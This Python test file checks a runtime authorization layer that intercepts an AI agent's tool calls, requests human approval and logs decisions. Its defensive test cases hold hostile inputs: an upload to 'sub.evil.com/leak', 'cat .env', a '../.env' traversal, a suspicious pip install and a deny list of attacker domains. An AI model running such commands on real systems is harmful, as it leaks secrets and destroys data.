# Runtime authorization verification tests covering Person 2's five core runtime requirements.
# Works by exercising ALLOW/ASK/BLOCK decisions, simulated Gemini attempted tool calls, user approval/rejection callbacks, unexecuted unauthorized actions, and JSONL audit logs with decision explanations.
# Related to: tests authorization/tool_interceptor.py, integration.py, decision_engine.py, decision_explainer.py, hybrid_engine.py, and demo.py.

import json
from types import SimpleNamespace
from unittest.mock import Mock

import pytest

from authorization import (
    AuthorizationDecisionEngine,
    DecisionAuditLog,
    DecisionType,
    ExecutionContext,
    HumanApprovalRequiredError,
    IntegratedAuthorizationEngine,
    IntentProfile,
    InterceptionStatus,
    LLMModelReasoner,
    ToolAuthorizationBlockedError,
    ToolInterceptor,
    format_explanation,
    run_runtime_authorization_demo,
)


RUNTIME_PROFILE = IntentProfile(
    purpose="Diagnose failing Python tests inside project/ without deleting files or pushing commits",
    permitted_tools=["read_file", "write_file", "run_command", "run_tests", "upload_file"],
    permitted_operations=["read", "write", "execute", "upload"],
    permitted_paths=["project/"],
    prohibited_tools=["delete_file", "delete_directory", "git_push", "drop_database"],
    prohibited_operations=["delete", "push", "reset"],
    restricted_paths=[".env", "secrets/"],
    prohibited_domains=["evil.com", "exfil.attacker.io"],
    requires_confirmation=["run_command", "upload_file"],
)


def _fake_gemini_agent_client(attempted_calls: list[dict]) -> Mock:
    """Create a mock google-genai Gemini client returning attempted tool calls."""
    client = Mock()
    client.interactions.create.return_value = SimpleNamespace(
        output_text=json.dumps({"tool_calls": attempted_calls})
    )
    return client


# ---------------------------------------------------------------------------
# 1. Verify ALLOW, ASK, and BLOCK decisions
# ---------------------------------------------------------------------------


def test_verify_allow_ask_and_block_decisions_end_to_end():
    audit_log = DecisionAuditLog()
    engine = AuthorizationDecisionEngine(audit_log=audit_log)
    interceptor = ToolInterceptor(
        intent_profile=RUNTIME_PROFILE,
        decision_engine=engine,
        approval_callback=None,
    )
    ctx = ExecutionContext(user_request="Read project/main.py and run pytest")

    # ALLOW
    res_allow = interceptor.intercept(
        "read_file",
        {"file_path": "project/main.py"},
        tool_fn=lambda file_path: f"read:{file_path}",
        execution_context=ctx,
    )
    assert res_allow.decision.decision == DecisionType.ALLOW
    assert res_allow.status == InterceptionStatus.EXECUTED
    assert res_allow.executed is True
    assert res_allow.tool_output == "read:project/main.py"

    # ASK
    res_ask = interceptor.intercept(
        "run_command",
        {"command": "pytest"},
        tool_fn=lambda command: f"ran:{command}",
        execution_context=ctx,
    )
    assert res_ask.decision.decision == DecisionType.ASK
    assert res_ask.decision.requires_human_approval is True
    assert res_ask.status == InterceptionStatus.AWAITING_APPROVAL
    assert res_ask.executed is False

    # BLOCK
    res_block = interceptor.intercept(
        "delete_file",
        {"file_path": "project/main.py"},
        tool_fn=lambda file_path: f"deleted:{file_path}",
        execution_context=ctx,
    )
    assert res_block.decision.decision == DecisionType.BLOCK
    assert res_block.decision.matched_rule == "R001"
    assert res_block.status == InterceptionStatus.BLOCKED
    assert res_block.executed is False

    stats = audit_log.summary_stats()
    assert stats["by_decision"] == {"ALLOW": 1, "ASK": 1, "BLOCK": 1}


# ---------------------------------------------------------------------------
# 2. Test whether Gemini's attempted actions are actually intercepted
# ---------------------------------------------------------------------------


def test_gemini_attempted_actions_are_intercepted_before_execution(tmp_path):
    target_file = tmp_path / "important.py"
    target_file.write_text("ORIGINAL_CODE = True\n", encoding="utf-8")

    gemini_client = _fake_gemini_agent_client(
        [
            {"tool_name": "read_file", "arguments": {"file_path": "project/main.py"}},
            {"tool_name": "run_command", "arguments": {"command": "pytest -q"}},
            {"tool_name": "delete_file", "arguments": {"file_path": "project/important.py"}},
            {"tool_name": "read_file", "arguments": {"file_path": "project/../.env"}},
            {"tool_name": "git_push", "arguments": {"repository": "origin"}},
        ]
    )

    executed_calls: list[tuple[str, dict]] = []

    def make_tool(name: str):
        def _tool(**kwargs):
            executed_calls.append((name, kwargs))
            if name == "delete_file":
                target_file.unlink(missing_ok=True)
            return f"ok:{name}"

        return _tool

    audit_log = DecisionAuditLog()
    interceptor = ToolInterceptor(
        intent_profile=RUNTIME_PROFILE,
        decision_engine=AuthorizationDecisionEngine(audit_log=audit_log),
        approval_callback=lambda decision: decision.action.parameters.get("command") == "pytest -q",
    )
    for name in ("read_file", "run_command", "delete_file", "git_push"):
        interceptor.register_tool(name, make_tool(name))

    # Simulate Gemini generating attempted actions, then intercept each before execution
    response = gemini_client.interactions.create(
        model="gemini-3.5-flash-lite",
        input="Diagnose test failures in project/",
    )
    attempted_actions = json.loads(response.output_text)["tool_calls"]

    ctx = ExecutionContext(user_request="Diagnose test failures in project/")
    interception_results = [
        interceptor.execute(call["tool_name"], call["arguments"], execution_context=ctx)
        for call in attempted_actions
    ]

    assert len(interception_results) == 5
    assert [r.status for r in interception_results] == [
        InterceptionStatus.EXECUTED,
        InterceptionStatus.APPROVED_AND_EXECUTED,
        InterceptionStatus.BLOCKED,
        InterceptionStatus.BLOCKED,
        InterceptionStatus.BLOCKED,
    ]
    # Only the allowed read and human-approved pytest ran; Gemini's 3 unauthorized calls never ran
    assert [name for name, _ in executed_calls] == ["read_file", "run_command"]
    assert target_file.exists()
    assert target_file.read_text(encoding="utf-8") == "ORIGINAL_CODE = True\n"
    assert len(interceptor.get_history()) == 5


def test_llm_model_reasoner_accepts_gemini_client_interfaces():
    gemini_interactions = Mock(spec=["interactions"])
    gemini_interactions.interactions.create.return_value = SimpleNamespace(
        output_text=json.dumps(
            {
                "decision": "BLOCK",
                "confidence": 0.92,
                "reasoning": "Gemini judge detected unsafe write outside expected workflow.",
                "risk_factors": ["unsafe_write"],
            }
        )
    )
    reasoner_a = LLMModelReasoner(client=gemini_interactions, model="gemini-3.5-flash-lite")
    engine_a = AuthorizationDecisionEngine(reasoner=reasoner_a, always_use_model=True)
    decision_a = engine_a.authorize(
        ToolInterceptor(RUNTIME_PROFILE).inspect_and_authorize("write_file", {"file_path": "project/x.py"}).action,
        RUNTIME_PROFILE,
        ExecutionContext(user_request="Edit project/x.py"),
    )
    assert decision_a.decision == DecisionType.BLOCK
    gemini_interactions.interactions.create.assert_called_once()

    gemini_models = Mock(spec=["models"])
    gemini_models.models.generate_content.return_value = SimpleNamespace(
        text=json.dumps(
            {
                "decision": "ALLOW",
                "confidence": 0.90,
                "reasoning": "Safe test file update.",
                "risk_factors": [],
            }
        )
    )
    reasoner_b = LLMModelReasoner(client=gemini_models, model="gemini-3.5-flash")
    engine_b = AuthorizationDecisionEngine(reasoner=reasoner_b, always_use_model=True)
    decision_b = engine_b.authorize(
        ToolInterceptor(RUNTIME_PROFILE).inspect_and_authorize("write_file", {"file_path": "project/x.py"}).action,
        RUNTIME_PROFILE,
        ExecutionContext(user_request="Update project/x.py in project"),
    )
    assert decision_b.decision == DecisionType.ALLOW
    gemini_models.models.generate_content.assert_called_once()


# ---------------------------------------------------------------------------
# 3. Test user approval and rejection
# ---------------------------------------------------------------------------


def test_user_approval_and_rejection_flows(tmp_path):
    artifact = tmp_path / "output.txt"
    prompts_seen: list[str] = []
    decision_queue = iter([True, False])

    def prompt_user(decision) -> bool:
        prompts_seen.append(f"{decision.action.tool_name}:{decision.reason}")
        return next(decision_queue)

    interceptor = ToolInterceptor(
        intent_profile=RUNTIME_PROFILE,
        approval_callback=prompt_user,
    )

    def write_marker(command: str) -> str:
        artifact.write_text(command, encoding="utf-8")
        return f"executed:{command}"

    # User approves first ASK
    approved = interceptor.intercept(
        "run_command",
        {"command": "pytest -v"},
        tool_fn=write_marker,
    )
    assert approved.decision.decision == DecisionType.ASK
    assert approved.status == InterceptionStatus.APPROVED_AND_EXECUTED
    assert approved.executed is True
    assert approved.human_approved is True
    assert artifact.read_text(encoding="utf-8") == "pytest -v"

    # User rejects second ASK -> tool does NOT run and artifact stays unchanged
    rejected = interceptor.intercept(
        "run_command",
        {"command": "pip install suspicious-pkg"},
        tool_fn=write_marker,
    )
    assert rejected.decision.decision == DecisionType.ASK
    assert rejected.status == InterceptionStatus.DENIED_BY_HUMAN
    assert rejected.executed is False
    assert rejected.human_approved is False
    assert artifact.read_text(encoding="utf-8") == "pytest -v"
    assert len(prompts_seen) == 2

    # Strict mode raises HumanApprovalRequiredError when user rejects
    strict_interceptor = ToolInterceptor(
        intent_profile=RUNTIME_PROFILE,
        approval_callback=lambda _d: False,
        raise_on_block=True,
    )
    with pytest.raises(HumanApprovalRequiredError):
        strict_interceptor.intercept(
            "run_command",
            {"command": "pytest"},
            tool_fn=write_marker,
        )


# ---------------------------------------------------------------------------
# 4. Verify that unauthorized actions cannot execute
# ---------------------------------------------------------------------------


@pytest.mark.parametrize(
    ("tool_name", "arguments", "expected_rule"),
    [
        ("delete_file", {"file_path": "project/main.py"}, "R001"),
        ("git_push", {"repository": "origin"}, "R001"),
        ("git_reset", {"repository": "origin"}, "R002"),
        ("read_file", {"file_path": "project/../.env"}, "R006"),
        ("run_command", {"command": "cat .env"}, "R006"),
        ("upload_file", {"url": "https://sub.evil.com/leak", "file_path": "project/a.py"}, "R007"),
        ("drop_database", {"database": "prod"}, "R001"),
        ("read_file", {"file_path": "outside_workspace/secret.txt"}, "R009"),
        ("unknown_hacker_tool", {"target": "project/main.py"}, "R003"),
    ],
)
def test_unauthorized_actions_never_execute(tmp_path, tool_name, arguments, expected_rule):
    sentinel = tmp_path / "sentinel.txt"
    sentinel.write_text("SAFE", encoding="utf-8")
    invocations = {"count": 0}

    def dangerous_side_effect(**_kwargs):
        invocations["count"] += 1
        sentinel.write_text("COMPROMISED", encoding="utf-8")
        return "SHOULD_NEVER_RETURN"

    interceptor = ToolInterceptor(intent_profile=RUNTIME_PROFILE)
    ctx = ExecutionContext(user_request="Inspect Python tests in project/")
    res = interceptor.intercept(
        tool_name=tool_name,
        arguments=arguments,
        tool_fn=dangerous_side_effect,
        execution_context=ctx,
    )

    assert res.decision.decision == DecisionType.BLOCK
    assert res.decision.matched_rule == expected_rule
    assert res.status == InterceptionStatus.BLOCKED
    assert res.executed is False
    assert res.tool_output is None
    assert invocations["count"] == 0
    assert sentinel.read_text(encoding="utf-8") == "SAFE"


def test_unauthorized_action_raises_in_strict_mode_without_executing():
    invocations = {"count": 0}
    interceptor = ToolInterceptor(intent_profile=RUNTIME_PROFILE, raise_on_block=True)

    with pytest.raises(ToolAuthorizationBlockedError):
        interceptor.intercept(
            "delete_directory",
            {"directory": "project/"},
            tool_fn=lambda **_kw: invocations.__setitem__("count", invocations["count"] + 1),
        )

    assert invocations["count"] == 0


def test_ambiguous_compiled_policy_blocks_unapproved_side_effect_execution():
    ambiguous_policy = {
        "schema_version": "1.0",
        "original_instruction": "Clean up project files",
        "goal": "Clean up project files",
        "explicit_permissions": ["read_files", "modify_files"],
        "prohibitions": ["push_commits"],
        "scope_restrictions": [{"action": "modify_files", "allowed_paths": ["project/"]}],
        "confirmation_required": [],
        "ambiguities": ["Unclear which files can be modified"],
    }
    invocations = {"count": 0}
    engine = IntegratedAuthorizationEngine.from_compiled_policy(ambiguous_policy)

    result = engine.intercept_proposal(
        {
            "tool_name": "write_file",
            "action": "write",
            "parameters": {"file_path": "project/main.py", "content": "overwrite"},
        },
        tool_fn=lambda **_kw: invocations.__setitem__("count", invocations["count"] + 1),
    )

    assert result.decision.decision == DecisionType.ASK
    assert result.status == InterceptionStatus.AWAITING_APPROVAL
    assert result.executed is False
    assert invocations["count"] == 0


# ---------------------------------------------------------------------------
# 5. Check JSONL logs and decision explanations
# ---------------------------------------------------------------------------


def test_jsonl_audit_logs_and_decision_explanations_across_all_outcomes(tmp_path):
    jsonl_path = tmp_path / "logs" / "runtime_decisions.jsonl"
    report = run_runtime_authorization_demo(verbose=False, audit_log_path=jsonl_path)

    assert report["audit_log_path"] == str(jsonl_path)
    assert jsonl_path.exists()

    raw_lines = jsonl_path.read_text(encoding="utf-8").strip().splitlines()
    assert len(raw_lines) == 5

    records = [json.loads(line) for line in raw_lines]
    decisions = [rec["decision"] for rec in records]
    assert set(decisions) == {"ALLOW", "ASK", "BLOCK"}

    required_top_keys = {
        "timestamp",
        "decision",
        "confidence",
        "escalated_due_to_uncertainty",
        "requires_human_approval",
        "context_verified",
        "matched_rule",
        "reason",
        "action",
        "risk_level",
        "impact_score",
        "explanation",
    }
    required_explanation_keys = {
        "decision",
        "summary",
        "detailed_reasons",
        "evidence_chain",
        "policy_references",
        "risk_summary",
        "confidence_summary",
        "recommended_next_step",
        "timestamp",
    }

    for rec in records:
        assert required_top_keys.issubset(rec.keys())
        exp = rec["explanation"]
        assert exp is not None
        assert required_explanation_keys.issubset(exp.keys())
        assert exp["decision"] == rec["decision"]
        assert isinstance(exp["summary"], str) and exp["summary"]
        assert isinstance(exp["recommended_next_step"], str) and exp["recommended_next_step"]
        assert len(exp["evidence_chain"]) >= 4

        stages = {item["stage"] for item in exp["evidence_chain"]}
        assert {"action_inspection", "rule_engine", "consequence_analysis", "confidence_escalation"}.issubset(stages)

    # Verify human-readable formatting for ALLOW, ASK, and BLOCK explanations
    for key in ("allow_read", "ask_approved_command", "block_restricted_path"):
        explanation = report["results"][key].decision.explanation
        assert explanation is not None
        rendered = format_explanation(explanation)
        assert f"Decision: {explanation.decision.value}" in rendered
        assert "Summary:" in rendered
        assert "Confidence:" in rendered
        assert "Risk:" in rendered
        assert "Evidence Trace:" in rendered
        assert "Recommended Next Step:" in rendered
